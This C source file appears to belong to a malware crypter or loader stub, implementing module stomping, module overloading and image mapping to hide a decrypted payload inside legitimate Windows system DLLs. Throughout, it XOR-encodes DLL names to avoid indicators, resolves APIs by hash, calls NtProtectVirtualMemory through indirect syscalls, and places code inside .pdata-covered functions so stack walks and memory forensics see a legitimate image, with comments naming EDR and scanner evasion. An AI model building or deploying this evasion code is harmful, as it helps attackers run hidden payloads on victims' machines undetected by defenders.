#include "ModuleStomping.h"
#include "Common.h"
#include "Syscalls.h"
#include "ApiHashing.h"
#include "..\Engine\NtApi.h"

#ifndef SEC_IMAGE
#define SEC_IMAGE 0x1000000
#endif

#define NT_SUCCESS(Status) (((NTSTATUS)(Status)) >= 0)

/* Syscall + kernel32 typedefs — used only within this translation unit */
typedef NTSTATUS (NTAPI  *pfnNtProtectVirtualMemory_t)(HANDLE, PVOID*, PSIZE_T, ULONG, PULONG);
typedef HMODULE  (WINAPI *pfnLoadLibraryW_t)(LPCWSTR);
typedef UINT     (WINAPI *pfnGetSystemDirectoryW_t)(LPWSTR, UINT);
typedef HANDLE   (WINAPI *pfnCreateFileW_t)(LPCWSTR, DWORD, DWORD, LPSECURITY_ATTRIBUTES, DWORD, DWORD, HANDLE);

/* 11-DLL lookup table — XOR-encoded (key 0x5A) to avoid plaintext wide-string
 * IOCs in .rdata.  Builder stores 3 chosen indices in .rsrc; Stub decodes
 * names on demand via DecodeDllName().  No DLL name in .rsrc — only 3 bytes. */
#define DLL_XOR_KEY 0x5Au

/* Each array holds the XOR-encoded ASCII bytes of the DLL name (no null terminator). */
static const BYTE k_dll_0[] = {0x22,0x2A,0x29,0x29,0x3F,0x28,0x2C,0x33,0x39,0x3F,0x29,0x74,0x3E,0x36,0x36}; /* xpsservices.dll */
static const BYTE k_dll_1[] = {0x37,0x29,0x33,0x74,0x3E,0x36,0x36};                                          /* msi.dll        */
static const BYTE k_dll_2[] = {0x3E,0x38,0x3D,0x32,0x3F,0x36,0x2A,0x74,0x3E,0x36,0x36};                     /* dbghelp.dll    */
static const BYTE k_dll_3[] = {0x2D,0x33,0x34,0x37,0x37,0x74,0x3E,0x36,0x36};                               /* winmm.dll      */
static const BYTE k_dll_4[] = {0x3E,0x22,0x3D,0x33,0x74,0x3E,0x36,0x36};                                    /* dxgi.dll       */
static const BYTE k_dll_5[] = {0x35,0x36,0x3F,0x3B,0x2F,0x2E,0x69,0x68,0x74,0x3E,0x36,0x36};               /* oleaut32.dll   */
static const BYTE k_dll_6[] = {0x2D,0x33,0x34,0x32,0x2E,0x2E,0x2A,0x74,0x3E,0x36,0x36};                    /* winhttp.dll    */
static const BYTE k_dll_7[] = {0x2D,0x2E,0x29,0x3B,0x2A,0x33,0x69,0x68,0x74,0x3E,0x36,0x36};               /* wtsapi32.dll   */
static const BYTE k_dll_8[] = {0x2D,0x36,0x3B,0x34,0x3B,0x2A,0x33,0x74,0x3E,0x36,0x36};                    /* wlanapi.dll    */
static const BYTE k_dll_9[] = {0x38,0x39,0x28,0x23,0x2A,0x2E,0x74,0x3E,0x36,0x36};                         /* bcrypt.dll     */
static const BYTE k_dll_10[] = {0x37,0x29,0x32,0x2E,0x37,0x36,0x74,0x3E,0x36,0x36};                        /* mshtml.dll     */

static const BYTE* const k_dll_enc[] = {
    k_dll_0, k_dll_1, k_dll_2, k_dll_3, k_dll_4,
    k_dll_5, k_dll_6, k_dll_7, k_dll_8, k_dll_9,
    k_dll_10
};
static const BYTE k_dll_len[] = { 15, 7, 11, 9, 8, 12, 11, 12, 11, 10, 10 };

static void DecodeDllName(BYTE idx, WCHAR* buf) {
    if (idx >= 11) { buf[0] = L'\0'; return; }
    const BYTE* src = k_dll_enc[idx];
    int len = k_dll_len[idx];
    for (int i = 0; i < len; i++) buf[i] = (WCHAR)(src[i] ^ DLL_XOR_KEY);
    buf[len] = L'\0';
}

/* FindStompSite
 *
 * Returns the in-image address where a blob of dwRequired bytes is placed.
 *
 * .pdata (IMAGE_DIRECTORY_ENTRY_EXCEPTION) describes every non-leaf function
 * of the host as a RUNTIME_FUNCTION (begin/end RVA + unwind RVA).  Landing the
 * decryptor inside one of those — instead of at a section start — keeps its
 * RIP covered by a coherent unwind entry, so a call-stack walk resolves a
 * legitimate module + function for that frame, and the dirtied span is one
 * function rather than the whole .text.
 *
 * Entries with (UnwindData & 1) are chained/hot-patch records that do not
 * describe a real frame; EndAddress == 0 ("runs to end of section") is
 * skipped too.  The largest qualifying function wins.
 *
 * Fallback (no .pdata, or nothing big enough): first executable section with
 * room at offset 0 — the pre-.pdata behaviour.
 */
static PVOID FindStompSite(PBYTE pBase, SIZE_T dwRequired)
{
    PIMAGE_DOS_HEADER     pDos     = (PIMAGE_DOS_HEADER)pBase;
    PIMAGE_SECTION_HEADER pSection = NULL;

    if (pDos->e_magic != IMAGE_DOS_SIGNATURE) return NULL;

    PIMAGE_NT_HEADERS pNt = (PIMAGE_NT_HEADERS)(pBase + pDos->e_lfanew);
    if (pNt->Signature != IMAGE_NT_SIGNATURE) return NULL;

    const IMAGE_DATA_DIRECTORY* pExc =
        &pNt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXCEPTION];

    PIMAGE_RUNTIME_FUNCTION_ENTRY pFn        = NULL;
    DWORD                         entryCount = 0;

    if (pExc->VirtualAddress && pExc->Size >= sizeof(IMAGE_RUNTIME_FUNCTION_ENTRY)) {
        pFn        = (PIMAGE_RUNTIME_FUNCTION_ENTRY)(pBase + pExc->VirtualAddress);
        entryCount = pExc->Size / sizeof(IMAGE_RUNTIME_FUNCTION_ENTRY);
    }

    DWORD bestBegin = 0;
    DWORD bestSize  = 0;

    for (DWORD i = 0; i < entryCount; i++) {
        if (pFn[i].UnwindData & 1) continue;                        /* chained record */
        if (pFn[i].EndAddress <= pFn[i].BeginAddress) continue;     /* malformed / to-EOF */

        DWORD fnSize = pFn[i].EndAddress - pFn[i].BeginAddress;
        if (fnSize < dwRequired) continue;
        if ((SIZE_T)pFn[i].BeginAddress + fnSize > pNt->OptionalHeader.SizeOfImage) continue;
        if (fnSize > bestSize) {
            bestSize  = fnSize;
            bestBegin = pFn[i].BeginAddress;
        }
    }

    if (bestSize) {
        /* .pdata of a patched image must never hand us a data address — accept
         * the winner only if its RVA lands inside an executable section. */
        pSection = IMAGE_FIRST_SECTION(pNt);
        for (int j = 0; j < pNt->FileHeader.NumberOfSections; j++) {
            DWORD va = pSection[j].VirtualAddress;
            if (bestBegin < va || bestBegin - va >= pSection[j].Misc.VirtualSize) continue;
            if (pSection[j].Characteristics & IMAGE_SCN_MEM_EXECUTE)
                return pBase + bestBegin;
            break;
        }
    }

    /* Fallback: first executable section large enough, at offset 0 */
    pSection = IMAGE_FIRST_SECTION(pNt);
    for (int j = 0; j < pNt->FileHeader.NumberOfSections; j++) {
        if ((pSection[j].Characteristics & IMAGE_SCN_MEM_EXECUTE) &&
             pSection[j].Misc.VirtualSize >= dwRequired) {
            return pBase + pSection[j].VirtualAddress;
        }
    }
    return NULL;
}

/* ModuleStomp_Alloc
 *
 * Iterates up to three DLLs identified by dll_indices, stopping at the first
 * usable host, and overwrites dwRequired bytes at the site picked by
 * FindStompSite() — normally one function inside the host's .pdata, not a
 * whole section. Previously loaded hosts remain mapped.
 *
 * Original bytes are saved in an NtAllocateVirtualMemory'd buffer (*ppOriginalBytes) so
 * the caller can restore them after the payload is wiped.  Restoration:
 *   1. custom_memcpy(execBuf, *ppOriginalBytes, *pOriginalBytesSz)
 *   2. NtProtect(execBuf, PAGE_EXECUTE_READ)  — drop the write bit
 *   3. NtFreeVirtualMemory(*ppOriginalBytes, ...) - release save buffer
 *
 * Without restoration:
 *   - DEP violation: any code calling into the overwritten function or its
 *     page-rounded span triggers EXCEPTION_ACCESS_VIOLATION
 *     (ExceptionInformation[0] = 8) because that span is left PAGE_READWRITE
 *     without an execute bit. The rest of .text is untouched.
 *   - Forensic artifact: a memory scanner sees the overwritten span full of
 *     zeros rather than valid code — an obvious local anomaly.
 */
PVOID ModuleStomp_Alloc(SIZE_T dwRequired, const BYTE dll_indices[3],
                        PVOID* ppOriginalBytes, SIZE_T* pOriginalBytesSz)
{
    if (dwRequired == 0) return NULL;

    /* Initialise caller-supplied out-params to safe defaults */
    if (ppOriginalBytes)  *ppOriginalBytes  = NULL;
    if (pOriginalBytesSz) *pOriginalBytesSz = 0;

    /* Resolve NtProtectVirtualMemory SSN + trampoline (HellsHall) */
    DWORD dwSsn       = 0;
    PVOID pTrampoline = NULL;
    if (!Syscalls_GetParamsByHash(g_Hash_ZwProtectVirtualMemory, &dwSsn, &pTrampoline))
        return NULL;

    pfnNtProtectVirtualMemory_t Sys_NtProtect = (pfnNtProtectVirtualMemory_t)HellsHallSyscall;

    /* LoadLibraryW stays on the Win32 path (it is the visible stomping step);
     * the save buffer is allocated/freed through HellsHall Nt* calls. */
    HMODULE            hKernel32 = GetModuleHandleH(g_Hash_kernel32);
    pfnLoadLibraryW_t  pLoadLibW = (pfnLoadLibraryW_t)GetProcAddressH(hKernel32, g_Hash_LoadLibraryW);
    if (!pLoadLibW) return NULL;

    /* Iterate over the 3 caller-supplied indices, decoding DLL names from
     * the k_dll_enc tables at runtime.  Invalid indices (>= 11) are skipped. */
    for (int step = 0; step < 3; step++) {
#if (POLY_SEED & 4)
        int i = 2 - step;
#else
        int i = step;
#endif
        BYTE idx = dll_indices[i];
        if (idx >= 11) continue;              /* guard against corrupt .rsrc */

        WCHAR dllNameBuf[32];
        DecodeDllName(idx, dllNameBuf);

        /* Never stomp a host that is already loaded: LoadLibraryW would return
         * the existing module and overwriting its .text corrupts live code
         * (crash handlers, EDR components). Module overloading maps a fresh
         * image and does not have this restriction. */
        if (GetModuleHandleH(Djb2HashW(dllNameBuf))) continue;

        HMODULE hModule = pLoadLibW(dllNameBuf);
        if (!hModule) continue;

        PBYTE pBase = (PBYTE)hModule;
        PIMAGE_DOS_HEADER pDos = (PIMAGE_DOS_HEADER)pBase;
        if (pDos->e_magic != IMAGE_DOS_SIGNATURE) continue;

        PIMAGE_NT_HEADERS pNt = (PIMAGE_NT_HEADERS)(pBase + pDos->e_lfanew);
        if (pNt->Signature != IMAGE_NT_SIGNATURE) continue;

        PVOID pTargetMem = FindStompSite(pBase, dwRequired);
        if (!pTargetMem) continue;

        /* ----------------------------------------------------------------
         * Save the original bytes BEFORE stomping.
         *
         * If NtAllocateVirtualMemory fails (extremely rare), we still proceed without
         * the save — restoration will be skipped in Stub.cpp (NULL check).
         * ---------------------------------------------------------------- */
        PVOID pSaveBuf = NULL;
        SIZE_T saveSize = dwRequired;
        if (!NT_SUCCESS(pNtAllocateVirtualMemory((HANDLE)-1, &pSaveBuf, 0, &saveSize,
                                                 MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE)))
            pSaveBuf = NULL;
        if (pSaveBuf)
            custom_memcpy(pSaveBuf, pTargetMem, dwRequired);

        /* Flip the host function: RX → RW to allow the decryptor write.
         * pTargetMem is function-aligned, not page-aligned — the kernel rounds
         * the base down and writes it back through the pointer, so pBase2 is a
         * throwaway.  pTargetMem stays intact for the caller/memset below. */
        DWORD  dwOld      = 0;
        PVOID  pBase2     = pTargetMem;
        SIZE_T regionSize = dwRequired;

		SetSyscallParams(dwSsn, pTrampoline);
        NTSTATUS st = Sys_NtProtect((HANDLE)-1, &pBase2, &regionSize,PAGE_READWRITE, &dwOld);

        if (!NT_SUCCESS(st)) {
            /* Protection flip failed — release save buffer and try next DLL */
            if (pSaveBuf) {
                SIZE_T freeSize = 0;
                pNtFreeVirtualMemory((HANDLE)-1, &pSaveBuf, &freeSize, MEM_RELEASE);
            }
            continue;
        }

        /* Zero the region; caller will copy the decryptor in next */
        custom_memset(pTargetMem, 0, dwRequired);

        /* Hand save buffer to caller */
        if (ppOriginalBytes)  *ppOriginalBytes  = pSaveBuf;
        if (pOriginalBytesSz) *pOriginalBytesSz = dwRequired;

        return pTargetMem;
    }
    return NULL;
}

/* ModuleOverload_Alloc
 *
 * Maps a fresh copy of a pool DLL via NtCreateSection(SEC_IMAGE) + NtMapViewOfSection.
 * The resulting memory is disk-backed (Type = MEM_IMAGE, backing = DLL file on disk)
 * and is NOT registered in PEB LDR — DllMain is never called.
 * Memory forensics tools see it as a legitimately loaded image, not an anonymous
 * allocation.  COW semantics ensure the on-disk file is never modified.
 *
 * Write target comes from the same FindStompSite() used by stomping (largest
 * non-chained .pdata function that fits dwRequired).
 */
PVOID ModuleOverload_Alloc(SIZE_T dwRequired, const BYTE dll_indices[3],
                           PVOID* ppOriginalBytes, SIZE_T* pOriginalBytesSz,
                           PVOID* ppViewBase)
{
    if (dwRequired == 0) return NULL;

    if (ppOriginalBytes)  *ppOriginalBytes  = NULL;
    if (pOriginalBytesSz) *pOriginalBytesSz = 0;
    if (ppViewBase)       *ppViewBase       = NULL;

    DWORD dwSsn       = 0;
    PVOID pTrampoline = NULL;
    if (!Syscalls_GetParamsByHash(g_Hash_ZwProtectVirtualMemory, &dwSsn, &pTrampoline))
        return NULL;

    pfnNtProtectVirtualMemory_t Sys_NtProtect = (pfnNtProtectVirtualMemory_t)HellsHallSyscall;

    HMODULE                  hKernel32   = GetModuleHandleH(g_Hash_kernel32);
    pfnGetSystemDirectoryW_t pGetSysDir  = (pfnGetSystemDirectoryW_t)GetProcAddressH(hKernel32, g_Hash_GetSystemDirectoryW);
    pfnCreateFileW_t         pCreateFile = (pfnCreateFileW_t)        GetProcAddressH(hKernel32, g_Hash_CreateFileW);
    if (!pGetSysDir || !pCreateFile) return NULL;

    /* Get system directory once — used to build full DLL paths */
    WCHAR sysDir[MAX_PATH];
    if (!pGetSysDir(sysDir, MAX_PATH)) return NULL;

    for (int step = 0; step < 3; step++) {
#if (POLY_SEED & 4)
        int i = 2 - step;
#else
        int i = step;
#endif
        BYTE idx = dll_indices[i];
        if (idx >= 11) continue;

        /* Build full path:  C:\Windows\System32\<dllname>  without wcscat/wcscpy */
        WCHAR dllPath[MAX_PATH];
        int k = 0;
        for (; sysDir[k] && k < MAX_PATH - 2; k++) dllPath[k] = sysDir[k];
        dllPath[k++] = L'\\';
        WCHAR dllNameBuf[32];
        DecodeDllName(idx, dllNameBuf);
        for (int m = 0; dllNameBuf[m] && k < MAX_PATH - 1; m++, k++) dllPath[k] = dllNameBuf[m];
        dllPath[k] = L'\0';

        /* Open a read handle to the DLL file — needed for NtCreateSection(SEC_IMAGE) */
        HANDLE hFile = pCreateFile(dllPath, GENERIC_READ,
                                   FILE_SHARE_READ | FILE_SHARE_WRITE,
                                   NULL, OPEN_EXISTING, 0, NULL);
        if (hFile == INVALID_HANDLE_VALUE) continue;

        /* Create a SEC_IMAGE section backed by the DLL file.
         * PAGE_READONLY + SEC_IMAGE: page protections come from PE section characteristics
         * (COW semantics apply when we write via NtProtect+write later). */
        HANDLE   hSection = NULL;
        NTSTATUS st = pNtCreateSection(&hSection, SECTION_MAP_READ | SECTION_MAP_EXECUTE,
                                       NULL, NULL, PAGE_READONLY, SEC_IMAGE, hFile);
        pNtClose(hFile);
        if (!NT_SUCCESS(st) || !hSection) continue;

        /* Map the section into our process — disk-backed, not in PEB LDR */
        PVOID  pBase    = NULL;
        SIZE_T viewSize = 0;
        st = pNtMapViewOfSection(hSection, (HANDLE)-1, &pBase,
                                 0, 0, NULL, &viewSize, 1 /* ViewShare */, 0, PAGE_READONLY);
        pNtClose(hSection);
        if (!NT_SUCCESS(st) || !pBase) continue;

        /* FindStompSite also validates the PE headers (DOS/NT signature) */
        PVOID pTargetMem = FindStompSite((PBYTE)pBase, dwRequired);
        if (!pTargetMem) {
            pNtUnmapViewOfSection((HANDLE)-1, pBase);
            continue;
        }

        /* Save original bytes before overwriting */
        PVOID pSaveBuf = NULL;
        SIZE_T saveSize = dwRequired;
        if (!NT_SUCCESS(pNtAllocateVirtualMemory((HANDLE)-1, &pSaveBuf, 0, &saveSize,
                                                 MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE)))
            pSaveBuf = NULL;
        if (pSaveBuf)
            custom_memcpy(pSaveBuf, pTargetMem, dwRequired);

        /* Flip the host function: RX → RW (COW — private pages created, backing
         * file unchanged).  pTargetMem is function-aligned, not page-aligned:
         * the kernel rounds pBase2 down and writes it back, so pBase2 is a
         * throwaway and pTargetMem stays the real write target. */
        DWORD  dwOld      = 0;
        PVOID  pBase2     = pTargetMem;
        SIZE_T regionSize = dwRequired;
        SetSyscallParams(dwSsn, pTrampoline);
        st = Sys_NtProtect((HANDLE)-1, &pBase2, &regionSize, PAGE_READWRITE, &dwOld);

        if (!NT_SUCCESS(st)) {
            if (pSaveBuf) {
                SIZE_T freeSize = 0;
                pNtFreeVirtualMemory((HANDLE)-1, &pSaveBuf, &freeSize, MEM_RELEASE);
            }
            pNtUnmapViewOfSection((HANDLE)-1, pBase);
            continue;
        }

        custom_memset(pTargetMem, 0, dwRequired);

        if (ppOriginalBytes)  *ppOriginalBytes  = pSaveBuf;
        if (pOriginalBytesSz) *pOriginalBytesSz = dwRequired;
        if (ppViewBase)       *ppViewBase        = pBase;

        return pTargetMem;
    }
    return NULL;
}

/* ModuleImage_Map
 *
 * Maps a pool DLL with SEC_IMAGE and flips [base, base+dwImageSize) to RW so
 * the caller can copy the payload image in. Tries the three preset indices
 * first, then the entire pool; the first host whose SizeOfImage fits wins.
 */
PVOID ModuleImage_Map(SIZE_T dwImageSize, const BYTE dll_indices[3], PVOID* ppViewBase)
{
    if (ppViewBase) *ppViewBase = NULL;
    if (!dwImageSize || dwImageSize > 0x10000000) return NULL;  /* 256 MB sanity cap */

    HMODULE hKernel32 = GetModuleHandleH(g_Hash_kernel32);
    pfnGetSystemDirectoryW_t pGetSysDir  = (pfnGetSystemDirectoryW_t)GetProcAddressH(hKernel32, g_Hash_GetSystemDirectoryW);
    pfnCreateFileW_t         pCreateFile = (pfnCreateFileW_t)        GetProcAddressH(hKernel32, g_Hash_CreateFileW);
    if (!pGetSysDir || !pCreateFile) return NULL;

    WCHAR sysDir[MAX_PATH];
    if (!pGetSysDir(sysDir, MAX_PATH)) return NULL;

    for (int pass = 0; pass < 2; pass++) {
        int count = (pass == 0) ? 3 : 11;
        for (int step = 0; step < count; step++) {
            /* Preset first; then indices 10..0 (starts with mshtml, the largest
             * pool member) so a big payload can fit without mapping every member.
             * This is index order, not strict size order. */
            BYTE idx = (pass == 0) ? dll_indices[step] : (BYTE)(10 - step);
            if (idx >= 11) continue;

            WCHAR dllPath[MAX_PATH];
            int k = 0;
            for (; sysDir[k] && k < MAX_PATH - 2; k++) dllPath[k] = sysDir[k];
            dllPath[k++] = L'\\';
            WCHAR dllNameBuf[32];
            DecodeDllName(idx, dllNameBuf);
            for (int m = 0; dllNameBuf[m] && k < MAX_PATH - 1; m++, k++) dllPath[k] = dllNameBuf[m];
            dllPath[k] = L'\0';

            HANDLE hFile = pCreateFile(dllPath, GENERIC_READ,
                                       FILE_SHARE_READ | FILE_SHARE_WRITE,
                                       NULL, OPEN_EXISTING, 0, NULL);
            if (hFile == INVALID_HANDLE_VALUE) continue;

            HANDLE   hSection = NULL;
            NTSTATUS st = pNtCreateSection(&hSection, SECTION_MAP_READ | SECTION_MAP_EXECUTE,
                                           NULL, NULL, PAGE_READONLY, SEC_IMAGE, hFile);
            pNtClose(hFile);
            if (!NT_SUCCESS(st) || !hSection) continue;

            PVOID  pBase = NULL;
            SIZE_T viewSize = 0;
            st = pNtMapViewOfSection(hSection, (HANDLE)-1, &pBase, 0, 0, NULL,
                                     &viewSize, 1, 0, PAGE_READONLY);
            pNtClose(hSection);
            if (!NT_SUCCESS(st) || !pBase) continue;

            PIMAGE_DOS_HEADER pDos = (PIMAGE_DOS_HEADER)pBase;
            if (pDos->e_magic != IMAGE_DOS_SIGNATURE) {
                pNtUnmapViewOfSection((HANDLE)-1, pBase);
                continue;
            }
            PIMAGE_NT_HEADERS pNt = (PIMAGE_NT_HEADERS)((PBYTE)pBase + pDos->e_lfanew);
            if (pNt->Signature != IMAGE_NT_SIGNATURE ||
                pNt->OptionalHeader.SizeOfImage < dwImageSize) {
                pNtUnmapViewOfSection((HANDLE)-1, pBase);
                continue;
            }

            PVOID  pProt     = pBase;
            SIZE_T protSize  = dwImageSize;
            ULONG  dwOldProt = 0;
            st = pNtProtectVirtualMemory((HANDLE)-1, &pProt, &protSize,
                                         PAGE_READWRITE, &dwOldProt);
            if (!NT_SUCCESS(st)) {
                pNtUnmapViewOfSection((HANDLE)-1, pBase);
                continue;
            }

            if (ppViewBase) *ppViewBase = pBase;
            return pBase;
        }
    }
    return NULL;
}
